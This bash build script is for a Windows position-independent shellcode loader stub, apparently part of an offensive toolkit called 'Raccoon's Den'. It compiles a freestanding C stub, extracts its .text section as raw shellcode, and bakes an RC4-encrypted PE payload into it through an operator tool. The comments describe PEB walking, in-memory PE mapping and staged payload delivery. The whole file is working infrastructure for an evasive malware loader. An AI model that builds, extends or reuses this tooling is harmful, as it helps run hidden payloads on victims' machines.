#!/usr/bin/env bash
# build.sh — Mode-3 PIC shellcode stub build (Raccoon's Den, BLUEPRINT_V5 TEIL 1).
#
# HONEST STATUS (see README.md):
#   Stage 1 (compile) and Stage 2 (flat .bin extraction) both run on the darwin
#   dev host with zig 0.16.0 + x86_64-w64-mingw32-objcopy. (Earlier revisions of
#   this script said Stage 2 was impossible here; it was a missing objcopy, and
#   the MinGW one Homebrew installs works with `-O binary --only-section=.text`.)
#   The LOADER LOGIC in stub.c — RC4 payload decode and the PE32+ in-memory map —
#   is implemented and HOST-TESTED (`build.sh test`, no Windows needed).
#
#   What the resulting .bin is NOT: a working end-to-end loader by itself.
#   Acquisition — baking a framed, RC4-encrypted PE after the config — is now
#   implemented by the operator-side Go tool in the repo, cmd/stubpack:
#
#       PAYLOAD=/path/to/rascal.exe ./build.sh pack
#
#   That appends [ stub_config_t (608 B) ][ u32be(len)||rc4(key,PE) ] to the .bin.
#   Still unimplemented (and fail-closed): the HTTPS fetch (fetch_https) and the
#   AES-256-GCM/argon2id path. The acquire->decode->exec chain has never been run
#   on Windows. The working staged-delivery path today is Mode 2 (cmd/stub, pure Go).
#
# Usage:
#   ./build.sh              # default: compile + flat .bin
#   ./build.sh build        # same
#   ./build.sh test         # host unit test of the pure logic (needs a C compiler)
#   ./build.sh pack         # bake PAYLOAD into stub.bin (needs the repo's Go + stub.bin)
#   ./build.sh test-build   # put the test and a build together
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
cd "$SCRIPT_DIR"
ROOT_DIR="$(cd "$SCRIPT_DIR/../.." && pwd)"

TARGET="${TARGET:-x86_64-windows-gnu}"
OUT_OBJ="${OUT_OBJ:-stub.o}"
OUT_BIN="${OUT_BIN:-stub.bin}"
OUT_PACK="${OUT_PACK:-stub.packed.bin}"
CC="${CC:-cc}"

CFLAGS=(
  -target "$TARGET"
  -Os
  -fno-builtin
  -ffreestanding
  -fno-stack-protector
  -fno-asynchronous-unwind-tables
  -fcf-protection=none
  # The flat .bin is extracted with --only-section=.text, so ANY .text reference
  # into another section is a dangling pointer at load time. clang vectorizes the
  # RC4 S-box init (S[i]=i) into a 32-byte .rdata constant, which produced exactly
  # two such references until vectorization was turned off here. run_build() also
  # CHECKS the COFF for section-target relocations and fails if one reappears.
  -fno-vectorize
  -fno-slp-vectorize
  -Wall -Wextra
)

usage() {
  sed -n '2,28p' "$0" | sed 's/^# \{0,1\}//'
}

# check_no_section_relocs fails the build if any .text relocation targets another
# SECTION (.rdata/.rodata/.data). Same-section (function) relocations are fine —
# their displacement is position-independent and stays correct when .text is
# copied verbatim; a section-target relocation does NOT, and becomes a dangling
# pointer in the flat .bin. This is not hypothetical: clang vectorized the RC4
# S-box init and emitted two .rdata references until -fno-vectorize was added.
check_no_section_relocs() {
  local objdump_bin=""
  for c in x86_64-w64-mingw32-objdump llvm-objdump objdump; do
    if command -v "$c" >/dev/null 2>&1; then objdump_bin="$c"; break; fi
  done
  if [ -z "$objdump_bin" ]; then
    echo "[!] no objdump/llvm-objdump found; cannot verify $OUT_OBJ is .text-only-safe." >&2
    echo "[!] Install binutils (x86_64-w64-mingw32-objdump) and retry." >&2
    exit 3
  fi

  local bad
  bad="$("$objdump_bin" -r "$OUT_OBJ" \
    | awk '/^RELOCATION RECORDS FOR \[\.text\]/{f=1;next} /^RELOCATION RECORDS FOR/{f=0} f && $3 ~ /^\./ {print}')"
  if [ -n "$bad" ]; then
    echo "[!] $OUT_OBJ .text references another SECTION; the flat .bin would be dangling:" >&2
    echo "$bad" >&2
    echo "[!] keep -fno-vectorize/-fno-slp-vectorize, or remove the constant table." >&2
    exit 4
  fi
  echo "    -> relocation check (.text references no other section): ok"
}

run_build() {
  echo "[*] Stage 1: compile (zig cc, freestanding COFF)"
  zig cc "${CFLAGS[@]}" -c stub.c -o "$OUT_OBJ"
  echo "    -> $OUT_OBJ"

  check_no_section_relocs

  echo "[*] Stage 2: extract flat PIC .bin from the .text section"
  # Prefer a real objcopy; zig objcopy cannot do COFF -> binary.
  OBJCOPY=""
  for c in x86_64-w64-mingw32-objcopy llvm-objcopy objcopy; do
    if command -v "$c" >/dev/null 2>&1; then OBJCOPY="$c"; break; fi
  done

  if [ -z "$OBJCOPY" ]; then
    echo "[!] no objcopy / llvm-objcopy / MinGW-objcopy found." >&2
    echo "[!] Flat .bin extraction requires one of these. Aborting rather than" >&2
    echo "[!] emitting a fake artifact." >&2
    exit 3
  fi

  echo "    using: $OBJCOPY"
  "$OBJCOPY" -O binary --only-section=.text "$OUT_OBJ" "$OUT_BIN"
  echo "    -> $OUT_BIN ($(wc -c < "$OUT_BIN") bytes)"

  echo "[*] NOTE: this .bin is inert until a payload is baked in. Bake it with"
  echo "    'PAYLOAD=/path/to/rascal.exe ./build.sh pack' (cmd/stubpack). The HTTPS"
  echo "    fetch and the AES/argon2id path remain unimplemented and fail closed."
}

# run_pack bakes a PE payload into the flat .bin using the repo's Go tool. The C
# side stays C; this only shells out to cmd/stubpack, which reuses pkg/loaderpack,
# so the frame format cannot drift from the Nim loader / Go decoder.
run_pack() {
  if [ ! -f "$OUT_BIN" ]; then
    echo "[!] $OUT_BIN not found — run './build.sh build' first." >&2
    exit 3
  fi
  if [ -z "${PAYLOAD:-}" ]; then
    echo "[!] set PAYLOAD=/path/to/rascal.exe (an amd64 PE32+)." >&2
    echo "[!]   PAYLOAD=... ./build.sh pack" >&2
    exit 2
  fi

  # KEY_HEX unset => cmd/stubpack generates a random 32-byte key and prints it.
  local key_args=()
  if [ -n "${KEY_HEX:-}" ]; then key_args=(-key-hex "$KEY_HEX"); fi

  echo "[*] Stage 3: bake $PAYLOAD into $OUT_PACK (cmd/stubpack)"
  ( cd "$ROOT_DIR" && go run ./cmd/stubpack \
      -stub "$SCRIPT_DIR/$OUT_BIN" \
      -payload "$PAYLOAD" \
      "${key_args[@]+"${key_args[@]}"}" \
      -out "$SCRIPT_DIR/$OUT_PACK" )
}

run_test() {
  echo "[*] Host test: pure logic only (-DRD_HOST_TEST removes the PEB walk)"
  trap 'rm -f stub_host.o test_stub' EXIT
  "$CC" -DRD_HOST_TEST -I. -Wall -Wextra -c stub.c -o stub_host.o
  "$CC" -I. -Wall -Wextra hosttests/stubcheck.c stub_host.o -o test_stub
  ./test_stub
}

case "${1:-build}" in
  build)      run_build ;;
  test)       run_test ;;
  pack)       run_pack ;;
  test-build) run_build; run_test ;;
  -h|--help|help) usage ;;
  *) echo "unknown subcommand: $1" >&2; usage; exit 2 ;;
esac
